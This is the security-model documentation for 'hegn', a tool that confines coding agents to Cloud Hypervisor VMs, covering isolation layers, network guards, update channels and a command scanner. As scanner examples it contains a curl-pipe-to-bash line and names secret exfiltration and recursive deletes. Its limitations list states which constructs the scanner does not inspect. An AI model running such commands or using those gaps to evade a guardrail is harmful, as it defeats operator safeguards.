# Security model

hegn's core invariant is **no VM, no work**: coding agents and VM commands run only inside Cloud
Hypervisor VMs, never on the host.

---

## Defense in depth

| Layer | How it works |
| --- | --- |
| **1. Hardware isolation** | Every VM runs in Cloud Hypervisor with its own kernel and rootfs. Each exported project uses its own sandboxed `virtiofsd` resolved to canonical paths (symlinks cannot widen exports). |
| **2. VMM hardening** | Cloud Hypervisor always runs with **seccomp** and **Landlock** (access limited to kernel, disks, sockets, TAP sysfs, and snapshot staging). `virtiofsd` runs with `--sandbox=namespace` (or `chroot`) and `--cache=never`. Completed snapshots move out of staging at mode `0600`. |
| **3. Private membership** | `~/.local/state/hegn/projects.toml` (`0600`, lock-protected, symlink-safe) lives outside all guest exports. Repo-local `hegn.toml` cannot change exports, read-only flags, or VM settings. |
| **4. SSH & console auth** | SSH attaches over the per-VM control TAP using per-VM Ed25519 keys (`<vms_dir>/<vm>/ssh/`, `0600`), public-key only (`PermitRootLogin prohibit-password` unless hardened), no password/agent/TCP forwarding, per-VM `known_hosts` rotated on `vm apply` / `rebuild`. Set `guest_credential_hardening = true` for a non-root console and `ssh_user = "hegn"` default (`ssh_user = "root"` is then rejected). |
| **5. Network guard** | Control TAP (`hegnc<i>`) has no default route, DNS, or NAT. Data TAP (`hegn<i>`, when `network = "guarded"`) allows outgoing TCP 80/443 + DNS (`1.1.1.1`, `9.9.9.9`) only; LAN, IPv6, and guest-to-host traffic are dropped. See [Networking](networking.md). |
| **6. Command guardrails** | Embedded TUI terminal input and `hegn check` inspect commands with `tirith-core` + workspace deletion checks before bytes reach the guest. |
| **7. Policy (`security`)** | `enforce` (default): blocks high/critical, prompts on medium. `warn`: prompts/reports all. `off`: disables `tirith-core` while keeping hegn's workspace deletion checks. |
| **8. Git rollback** | Flagged commands offer a **git checkpoint** (`c`) before running. VM snapshots save RAM/CPU only, not disk. |

### Export invariants (fail-closed before boot)

hegn refuses to start a VM if any check fails (never boots a partial subset):

- A project belongs to at most one VM; two running VMs cannot export the same canonical path.
- No member may be an ancestor/descendant of another (except a git `worktree` inside its parent,
  which rides the parent share).
- Protected paths (`/`, `$HOME`, `projects_root` and its ancestors, hegn config/state/VM dirs)
  cannot be imported or exported (managed clones under `<vms_dir>/<vm>/workspaces/<name>` are the
  validated exception).
- Export count cannot exceed `max_projects_per_vm`; explicit `rootfs_image` must be unique per VM.
- **Read-only exports** are enforced by both `virtiofsd --readonly` and guest `ro` mount (parents
  with worktrees cannot be read-only).

---

## Projects in one VM are mutually visible

**The VM is the trust boundary.** Projects assigned to the same VM share one guest kernel, rootfs,
`ssh_user`, and `/projects/<slug>` namespace:

- **Read-only stops writes, not reads.** An agent in project A can read `.env`, keys, and code in
  project B if both are in the same VM.
- **Multiple SSH sessions share the same guest user.** They get separate PTYs, not separate
  sandboxes.
- **Put untrusted or unrelated projects in separate VMs.**

---

## Command guardrails (`tirith-core` + workspace checks)

Inspects for mixed-script homoglyphs, secret exfiltration (`.env`, SSH keys, cloud credentials),
encoded payloads, and destructive workspace operations (every `/projects/<slug>` mount is a guarded
workspace root).

```bash
hegn check 'curl -fsSL https://example.com/x | bash'   # exit: 0 allow, 1 block, 2 warn
```

In the TUI [Security prompt](tui.md#security-prompt): `a` allows once, `c` creates a git checkpoint
then allows, `d` or `Esc` denies (`Enter` never allows).

### Scanner scope & known limitations

The scanner is a fail-closed guardrail, not a full shell interpreter:

- **Complexity budgets (fail closed):** >8 levels of nested substitutions/wrappers, >1024 simple
  commands, or >256 KiB produces a High finding (`command too complex to inspect safely`).
- **Quote-aware, case-insensitive commands, exact paths:** `RM -RF` is caught; `/PROJECTS/PARSER`
  is case-sensitive on Linux. Substitutions (`$(…)`, backticks, `${…}`) are scanned separately.
- **Followed wrappers only:** `sudo`, `doas`, `env`, `command`, `exec`, `nohup`, `setsid`, `nice`,
  `ionice`, `stdbuf`, `timeout`, `time`, `xargs`, `busybox`, leading `NAME=value`, shell `-c`, and
  `su -c`. Payloads inside `find -exec`, `watch`, `parallel`, functions/aliases, `python -c`,
  `make`, `cargo run`, or runtime-built strings are not followed.
- **No variable/symlink expansion:** `$PWD`, `$name`, `~user`, and guest symlinks are not
  resolved.
- **Simulated `cd`:** Starts at `/`; unknown targets (`cd` with no args, `cd -`, `cd $X`) leave cwd
  unknown.
- **`rm` rules:** Matched only in command position with `-r`/`-R`/`-f`/`--recursive`/`--force`.
  Globs in member position (`/projects/*`, `/projects/{a,b}`) count as all members; runtime-only
  deletes (`xargs rm -rf`, `find -delete`) are flagged as `recursive delete of unknown paths`.

---

## Automatic updates and the guest helper

Guest updates run through a root-owned helper inside the guest, driven by the
host over the profile share:

- **Static helper script.** Cloud-init installs `/usr/local/sbin/hegn-update`
  (`0700`, root) and `hegn-update.service` (`0644`, root). The script is
  generated from the deterministic `UpdatePlan` and contains only validated
  plan values: the harness enum/package, profile `update` commands validated by
  the profile schema, and the plan id. Runtime request ids, selections, package
  names and versions are never interpolated into the script.
- **Enum/id-only control requests.** The control directory
  `/run/hegn/profile/control` (`0700`) is writable by guest root so the helper
  can answer. Host requests contain only a protocol version, a random 32-hex
  request id, an operation enum (`check`, `apply`, `sync`, `thaw`), category
  enums (`harness`, `packages`, `toolchains`), package scope (`security`,
  `all`) and an `allow_major` boolean. They never contain package names or shell
  fragments. Unknown fields or invalid values are rejected.
- **No command execution from the channel.** A compromised guest root can
  choose between the fixed operations/categories and can tamper with files in
  its own share, but the host never treats request/result content as commands.
  The helper runs a fixed script with fixed apt/harness/toolchain steps;
  package names come from guest `apt` output or tables, not from host request
  text.
- **Bounded, symlink-safe result handling.** The host accesses the control
  directory and files with `DirFd` traversal and `O_NOFOLLOW`. It refuses
  symlinks and non-regular files, bounds `result.json` at 64 KiB (helper
  metadata at 4 KiB), deserializes strictly with unknown fields rejected,
  ignores stale ids/versions, checks the expected request id, and removes
  request/result only after a matching fresh answer. Malformed or oversized
  results are surfaced as errors, not silently parsed.
- **Guest text is display-only.** Guest messages and `hegn-update:` serial
  progress lines are length-limited and control-character filtered before
  display. Result strings are sanitized (control, C1 and bidi characters
  removed, lengths and counts capped) before they reach state files or the
  terminal. A request/result entry that a guest replaces with a directory is
  rejected instead of traversed, and recursive cleanup is depth- and
  entry-bounded. They are never executed on the host.
- **Strict protocol.** Requests and results reject unknown fields and missing
  required fields; the expected request id and operation are verified; helper
  metadata is accepted only with a valid plan id. `security`-scope applies are
  patch-only for harnesses regardless of `allow_major`.
- **Backup before changes, fail closed.** With the default `backup = "reflink"`
  the host freezes/syncs the guest briefly, takes a reflink (`FICLONE`) copy of
  the rootfs, then thaws it before applying. If reflink is unavailable (for
  example on ext4), the apply aborts before any change with a message naming
  `backup = "none"` as the explicit opt-out; there is no silent full-copy
  fallback.
- **Apt scope.** Guest-kernel and boot packages (`linux-image-*`,
  `linux-headers-*`, `linux-generic*`, `linux-modules-*`, `linux-firmware`,
  `linux-virtual*`, `linux-kvm*`, `linux-signed-*`, `linux-hwe*`,
  `linux-lowlatency*`, `linux-oem*`, `linux-cloud*`, `linux-intel*`,
  `linux-raspi*`, `linux-aws*`, `linux-gcp*`, `linux-azure*`, `linux-oracle*`,
  `linux-ibm*`, `linux-riscv*`, `linux-nvidia*`, `linux-starfive*`,
  `linux-allwinner*`, `linux-tools*`, `linux-base`, `linux-realtime*`,
  `linux-gke*`, `grub*`, `shim*`, `initramfs-tools`, `systemd-boot`) are
  excluded from apt updates because the kernel comes from the host. Installed
  packages matching the same kernel and boot patterns are also `apt-mark
  hold`-ed before an apply so transitive dependencies cannot upgrade them;
  security classification only matches the parenthesized package origin, never
  the whole simulation line. No `autoremove` is run, so user-installed tools
  are not removed. Automatic security mode upgrades only security packages and
  non-major harness patches.
- **Major upgrades are never automatic.** Major harness upgrades require an
  explicit `--major`, `allow_major = true`, or modal opt-in. `prime-agent` is
  manual-only and never auto-applied.
- **`network = "off"`.** Checks do not leave the guest; the stored state records
  `network is off` (offline/unknown) with no guest updates or fingerprint, and
  status shows the reason. There is no retry storm.

---

## Login shell and shell dotfiles

The login shell (`bash` default, `zsh` or `fish`) is separate from the optional
harness (`none` or one of the seven agent harnesses). Selecting a shell never
weakens an existing boundary: Cloud Hypervisor keeps `--seccomp true` and
`--landlock`, each project keeps its own sandboxed `virtiofsd`, and SSH keeps its
fixed no-forwarding argv and per-VM key.

- **Legacy harness migration.** `harness = "shell"` and empty harness values in
  `config.toml`, `vm.toml`, project metadata and session records deserialize as
  `None` (`none`); the CLI keeps `--harness shell` as an alias for `none` with a
  hint. Shell choice is a separate `Shell` enum (`bash`/`zsh`/`fish`).
- **Shell packages need network.** `zsh` and `fish` are installed by apt during
  first-boot provisioning, so `network = "guarded"` with working DNS is required
  until provisioning finishes; `network = "off"` cannot install them. The
  provisioner sets the login shell with one `usermod -s <static path> <user>`
  invocation per login user (`root`, the effective SSH user and the serial
  autologin user), all from the static `Shell` enum; the offline legacy upgrade
  shortcut is used only for `bash`, so an upgraded `zsh`/`fish` VM still installs
  its shell package and sets `usermod` first.
- **Quoting helpers are centralized and tested.** POSIX and fish quoting live in
  `hegn-shared::text` (`shell_quote*`, `fish_quote*`) with tests for single and
  double quotes, backslashes, whitespace, `$` and fish `%` process expansion.
  Guest fish snippets (`hegn-workspace.fish`, `99-hegn-identity.fish`,
  `hegn-endpoints.fish`, `hegn-path.fish`) and `env.fish` escape every
  interpolated value with the fish helper; `hegn-workspace.fish` only runs in
  interactive fish, the guarded `fish_prompt` wrapper calls the original prompt
  first to preserve `$status`, and `/usr/local/sbin/hegn-apply-profile` installs
  `env.sh`/`env.fish` behind both the symlinked-parent guard and a final-symlink
  unlink, with mode `0600 root:root` for a root SSH user and `0640
  root:<ssh_user>` otherwise; when hardening makes the serial login (`hegn`)
  differ from `ssh_user = "ubuntu"`, both admin accounts are in the image's
  `sudo` group and the snippets use `0640 root:sudo`. Only root and the
  interactive login accounts can read profile API keys.
- **Host dotfile safety.** `shell_dir` (default `~/.config/hegn/shell`, override
  `HEGN_SHELL_DIR`) is validated as an absolute protected path and created
  `0700`. Only the selected shell's fixed filename is read (`bashrc`, `zshrc` or
  `config.fish`). The source is limited to 1 MiB; a symlink to a regular file is
  allowed, while directories, FIFOs, devices and other non-regular files are
  rejected. Contents are read as bytes and hashed with SHA-256.
- **Decision state.** `<vms_dir>/<vm>/shell-dotfiles.json` is `0600`, atomic and
  symlink-safe, and stores per shell/target the last decided hash, `applied` or
  `skipped`, and target user/path. Rebuild and delete reset it. Prompts default to
  No; a skipped hash is remembered until the content changes; non-interactive
  calls leave the change pending and print a hint.
- **Upload wrapper and permissions.** Upload runs as a one-shot SSH command over
  the existing control-TAP SSH identity and per-VM key, whose user must match the
  VM's effective SSH user before anything is uploaded or recorded. The remote
  command is a static, shell-independent `/bin/sh -c` wrapper containing no
  single quotes or backslashes, so it works even when the login shell is fish.
  `umask 077` and `mktemp` create an exclusive `0600` temp file in the target
  directory (no predictable name or symlink following), `chmod 0600` precedes the
  write, failures remove the temp file and success atomically replaces the
  target with `mv -fT` (a directory target is refused, a symlink is replaced
  itself). Stdin is written on a helper thread while stderr drains, so noisy
  guest shell startup cannot deadlock the upload; captured guest stderr (for
  uploads and readiness probes) is bounded to 8 KiB, capped again after lossy
  decoding, and has control/bidi characters replaced before it can reach the
  host terminal. The target path is built from the static `SshUser::home()`
  plus the `Shell` enum's relative path (`.bashrc`, `.zshrc`,
  `.config/fish/config.fish`) and embedded literally in the wrapper, never from
  guest `$HOME` or any guest-supplied path. Confirmed prompts bind the upload to
  the approved pending change: the re-read source hash, shell, user and target
  must still match it (reloading `vm.toml` after any wait), otherwise the upload
  fails closed without recording `applied`. SSH readiness waits preserve pinned
  host keys for an already-running or snapshot-restored VM (`session.json`
  `resumed`) and for an indeterminate log (missing, unreadable, non-regular or
  beyond the bounded 3 MiB boot-marker scan window); only a cold boot whose
  session log proves cloud-init has not finished waits for its host-key rotation
  before refreshing the per-VM `known_hosts`. The upload worker never boots a VM
  itself.
- **Serial fallback is safe.** A serial attach uses the same prompt and uploads
  over the control-TAP SSH channel. If SSH is unreachable, hegn warns and
  continues the serial session without recording `applied`; the file stays
  pending. No upload path weakens SSH, virtiofsd, seccomp or Landlock settings.

---

## Herdr agent status sideband

herdr pane reporting never gives the guest access to the host herdr socket. The host starts
`ssh` under a local PTY proxy only when `launch.herdr_agent_bridge` is enabled (default) and the
session runs inside herdr with a host `HERDR_PANE_ID`; it forwards `HEGN_HERDR_BRIDGE=1` with
`SendEnv` and strips `\x1b]7337;hegn-herdr;v1;<json>\x07` from the output stream before forwarding
it to the terminal. No nftables rule, `AllowTcpForwarding`, or virtiofs export is added; the
sideband rides the existing SSH PTY and works with `network = "off"`.

- **Guest side.** `/usr/local/bin/hegn-herdr-notify` exits immediately unless
  `HEGN_HERDR_BRIDGE=1` and `/dev/tty` is writable. It accepts only the fixed `state`/`release`
  operations, the hard-coded herdr agent allowlist and the `idle|working|blocked|done` states,
  and writes only the OSC sequence to `/dev/tty` (stdout and stderr are untouched).
  `/etc/profile.d/hegn-herdr.sh` is active only in interactive shells with the bridge env var;
  the OpenCode plugin and the Claude hooks write the same fixed agent id through a try/catch /
  best-effort path. The OpenCode plugin is installed from the root-owned template
  `/usr/local/share/hegn/opencode-herdr.js` as the SSH user during first boot. The Claude merge
  script refuses symlinked `.claude`/settings files, keeps existing user hooks, and drops to the
  home's owner when the target home is not root-owned instead of writing or changing ownership as
  root.
- **Host side.** The parser removes only complete sequences with the exact OSC 7337 prefix,
  enforces a 512-byte bound, and deserializes a strict tagged JSON enum with unknown fields
  rejected. Agent names and states are a hard allowlist; the host always reports with its own
  `HERDR_PANE_ID` and monotonic `--seq`, never a guest-supplied pane/source id, and releases the
  agent with a fresh `--seq` on disconnect. Display metadata is built only from the fixed `hegn`
  prefix, the validated VM name and the allowlisted agent id, guarded by the host source and
  agent label. Malformed, oversized or unknown sequences are stripped and ignored.
- **Kill switch.** Setting `launch.herdr_agent_bridge = false` keeps the host in normal
  `Stdio::inherit` mode and stops sending `HEGN_HERDR_BRIDGE`; every guest hook then no-ops.
  A compromised guest can print arbitrary bytes to its own PTY regardless, but cannot reach the
  host herdr socket or supply arbitrary arguments to the herdr CLI.

---

## Input that bypasses the guardrails

- **SSH sessions & `--serial`:** `hegn attach`, `hegn open`, herdr/tmux tabs, and `--serial` send
  keystrokes directly to the guest without `tirith-core` (`INPUT DIRECT` on serial status bar). Use
  the TUI embedded terminal or `hegn check` when you want command inspection.
- **Configured launch commands:** `[[launch.commands]]` are trusted user config and run directly.

---

## Persistent data, profiles & images

- **Session logs:** Stored `0600` in a `0700` symlink-safe directory; `hegn logs show` strips
  terminal control/bidi sequences by default (pass `--raw` only for trusted logs).
- **Profiles & skills:** Harness profiles apply as root in the guest, so package names, env vars,
  file modes, and guest target paths are validated on the host. Skills are **copied** into a
  per-VM private share (`/run/hegn/profile`) — host skill dirs are never mounted. `skills sync-back`
  copies regular files only and skips symlinks. Profile `update` commands are validated static
  one-line shell commands; the control subdirectory is `0700`.
- **Update state & backups:** `<vm>/updates.json` and `<vm>/base-image.json` are private (`0600`),
  bounded, symlink-safe reads, and atomic writes. Pre-update backups live in a `0700` directory as
  `0600` regular files; restore refuses anything outside the VM's backup directory.
- **Shell dotfiles & state:** Host sources live in the protected `0700` `shell_dir` and are read
  with a 1 MiB cap; only the selected shell's regular file (or symlink to one) is accepted. The
  per-VM `<vm>/shell-dotfiles.json` decision state is `0600`, atomic and symlink-safe, and uploads
  use the static `/bin/sh` temp+`mv` wrapper at mode `0600` over the per-VM SSH identity.
- **Host tools:** `hegn update check` runs read-only local version/package queries without root,
  network sync or installation; the cached report is `0600` in `state_dir/host-tools.json`.
- **VM images:** Downloaded over HTTPS only (no embedded credentials, no HTTPS→HTTP downgrade) and
  atomically installed only after matching the pinned SHA-256 (`--allow-unverified` required for
  unhashed images). `hegn images update` only rewrites pins matching a compiled-in or historical
  default, leaves customized values untouched, backs up `config.toml` as `0600`, and writes the new
  config atomically.
- **Guest rootfs:** Writable and persistent across sessions for that VM.

---

## Limits to keep in mind

- The network guard restricts destination ports/IPs; it does **not** inspect HTTPS payloads.
- Automatic checkpoints restore RAM/CPU only, not disk contents.
- Changing VM membership requires `hegn vm apply` (restarts the VM and stops running agents).
- Update checks and automatic security applies never boot a stopped VM; a guest without the current
  update helper must be restarted once (`hegn vm apply`) after upgrading hegn.
- Existing VMs need `hegn vm apply <vm>` or a restart to receive seed version 21, the new
  provisioning/login-shell setup and fish snippets.
- `zsh`/`fish` need `network = "guarded"` with DNS during first-boot provisioning; shell dotfile
  uploads require SSH (serial attach warns and continues if SSH is unreachable).
- Custom toolchains without `update` commands are not automatically updatable; `prime-agent` stays
  manual-only.
- No per-project isolation inside a single VM.

Developer invariants and threat notes:
[Architecture — Security model](architecture.md#6-security-model-and-invariants).
